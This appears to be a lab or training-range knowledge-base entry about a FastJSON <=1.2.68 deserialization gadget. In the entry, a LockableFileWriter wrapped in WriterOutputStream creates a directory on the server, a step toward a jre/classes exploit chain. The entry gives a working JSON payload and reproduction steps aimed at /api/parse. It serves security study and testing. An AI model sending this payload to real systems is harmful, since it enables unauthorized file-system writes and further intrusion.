---
id: v168-lockable-dir
title: LockableFileWriter Creates a Directory
category: FastJSON <=1.2.68 File Read/Write
navLabel: Create directory
navOrder: 20
learnOrder: 34
difficulty: Beginner
affected: Original scenario
scenario: v168-lockable-dir
businessEndpoint: /api/parse
businessField: prefs
summary: The jre/classes exploit in the knowledge base requires creating a directory first. This range only validates the directory-creation side effect; this round produced no new directory proof on 1.2.47, so the 1.2.47 page is not lit and remains preview-only.
source: 1.0.0
versions: <=1.2.68
---

# LockableFileWriter Creates a Directory

## Overview
The jre/classes exploit in the knowledge base requires creating a directory first. This range only validates the directory-creation side effect; this round produced no new directory proof on 1.2.47, so the 1.2.47 page is not lit and remains preview-only.

## Scenario information
- Version: tested on 1.2.68
- JDK: 8
- Target: /jsp-safe/hello.jsp

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in expert mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (original scenario)
```json
{
  "@type":"java.lang.AutoCloseable",
  "@type":"org.apache.commons.io.output.WriterOutputStream",
  "writer":{"@type":"org.apache.commons.io.output.LockableFileWriter","file":"<LEGACY_PROJECT_ROOT>/poc-temp/write/v168-lockable-existing.txt","encoding":"UTF-8","append":true,"lockDir":"<LEGACY_PROJECT_ROOT>/poc-temp/write/lockable-created-dir"},
  "charset":"UTF-8",
  "bufferSize":8193,
  "writeImmediately":true
}
```

## Notes
This article was imported in full from the 1.0.0 original project scenario "LockableFileWriter Creates a Directory" to keep the knowledge entry complete; detailed chain-level tracking can be expanded in later versions.

## Sources
- FastJSON Range 1.0.0 scenario: `v168-lockable-dir`
- Default endpoint: `/api/parse`
